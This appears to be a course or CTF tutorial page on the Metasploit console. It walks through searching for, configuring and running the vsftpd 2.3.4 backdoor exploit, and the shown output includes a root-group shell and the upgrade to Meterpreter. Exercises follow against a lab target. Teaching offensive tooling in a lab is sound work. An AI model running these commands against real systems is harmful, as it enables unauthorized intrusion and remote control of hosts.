Metasploit is an exploitation framework: it brings together modules (search, exploits, payloads, post-exploitation)
behind a single console.

https://www.metasploit.com/

## Starting the console

From your terminal (xterm):

```
$ msfconsole
```

A few useful commands inside `msfconsole`:

- `ls`, `history`: work as in a regular shell.
- `ping -c 1 127.0.0.1`: system commands pass straight through.
- `back`: leaves the current module's context (`use`).

## Searching for a module

```
msf6 > search vsftpd 2.3.4

Matching Modules
================

   #  Name                                   Disclosure Date  Rank       Check  Description
   -  ----                                   ---------------  ----       -----  -----------
   0  exploit/unix/ftp/vsftpd_234_backdoor   2011-07-03        excellent  No     VSFTPD v2.3.4 Backdoor Command Execution
```

`info 0` shows the details of module index 0. The `Rank` column shows how reliable the exploit is:

| Rank | Meaning |
|---|---|
| Excellent | Never crashes the target service |
| Great | Auto-detects version and options |
| Good | Works by default in common cases |
| Normal | Depends on the exact service version |
| Average | Hard to exploit reliably |
| Low | Less than half the time |
| Manual | Unstable, needs manual tuning |

## Choosing and configuring a module

```
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > show options

msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 203.0.113.10
RHOSTS => 203.0.113.10
```

`setg` sets an option for every module in the session (`RHOSTS`, for instance, when several modules target the same host).

## Payload

```
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > show payloads
```

Only lists payloads **compatible** with the chosen module. For an exploit that directly opens a command shell (like this
one), there is often nothing to configure: the module handles the connection itself. For other modules, you choose between
a payload that connects back to the attacker (`reverse_tcp`, the simplest option when the target sits behind a permissive
outbound firewall) and one that waits for an incoming connection (`bind_tcp`).

## Running the exploit

```
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > check
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > exploit

[*] 203.0.113.10:21 - Banner: 220 (vsFTPd 2.3.4)
[*] 203.0.113.10:21 - USER: 331 Please specify the password.
[+] 203.0.113.10:21 - Backdoor service has been spawned, handling...
[+] 203.0.113.10:21 - UID: uid=2000(ftp) gid=0(root) groups=0(root)
[*] Found shell.
[*] Command shell session 1 opened (203.0.113.1:39279 -> 203.0.113.10:6200)

id
uid=2000(ftp) gid=0(root) groups=0(root)
exit
[*] 203.0.113.10 - Command shell session 1 closed.
```

`check` tests whether the target is vulnerable without exploiting it (only some modules support this). This example comes
from the original disclosure of the flaw (CVE-2011-2523): a backdoor was inserted into vsftpd's source code between
30 June and 3 July 2011; it triggers when a username containing `:)` is sent, and opens a command shell on port 6200.

On recent Metasploit versions this module alone isn't always enough: its default payload may need tools the target
lacks (`show payloads` lists what's available), and `LHOST` is required. See the [challenge](#c-ctf-metasploit-vsftpd-234)
page for a command that works against the provided target.

## Working in a session

```
msf6 > sessions

Active sessions
===============

  Id  Name  Type          Information    Connection
  --  ----  ----          -----------    ----------
  1         shell unix     ftp @ target   203.0.113.1:39279 -> 203.0.113.10:6200

msf6 > sessions -i 1
[*] Starting interaction with 1...
```

`Ctrl-Z` (or `background`) puts the session in the background without closing it. A plain shell is awkward to work with
(no autocomplete, easy to kill): you can upgrade it to a much richer **Meterpreter** session:

```
msf6 > background
msf6 > search shell_to_meterpreter
msf6 > use post/multi/manage/shell_to_meterpreter
msf6 post(multi/manage/shell_to_meterpreter) > show options
msf6 post(multi/manage/shell_to_meterpreter) > sessions -l
msf6 post(multi/manage/shell_to_meterpreter) > set SESSION 1
msf6 post(multi/manage/shell_to_meterpreter) > run
```

Once in the new Meterpreter session:

```
msf6 > sessions -i 2
meterpreter > sysinfo
```

## Exercises

Start the instance below, then attack it from your xterm with `msfconsole`: it's a real service, with five distinct
targets (FTP, SSH, HTTP, IRC, MySQL) on the same machine. A possible order:

1. Reconnaissance: [SSH](#c-ctf-metasploit-ssh-version), [HTTP](#c-ctf-metasploit-http-version),
   [port scan](#c-ctf-metasploit-portscan).
2. FTP: [anonymous access](#c-ctf-metasploit-ftp-anonymous), [find the vsftpd module](#c-ctf-metasploit-vsftpd-module),
   [exploit it](#c-ctf-metasploit-vsftpd-234).
3. HTTP: [hidden folder](#c-ctf-metasploit-http-hidden).
4. IRC: [find the UnrealIRCd module](#c-ctf-metasploit-irc-module), [exploit it](#c-ctf-metasploit-unrealircd).
5. MySQL: [find the password](#c-ctf-metasploit-mysql-module), [read the database](#c-ctf-metasploit-mysql).
6. Post-exploitation: [upgrade a shell to Meterpreter](#c-ctf-metasploit-shell-to-meterpreter).
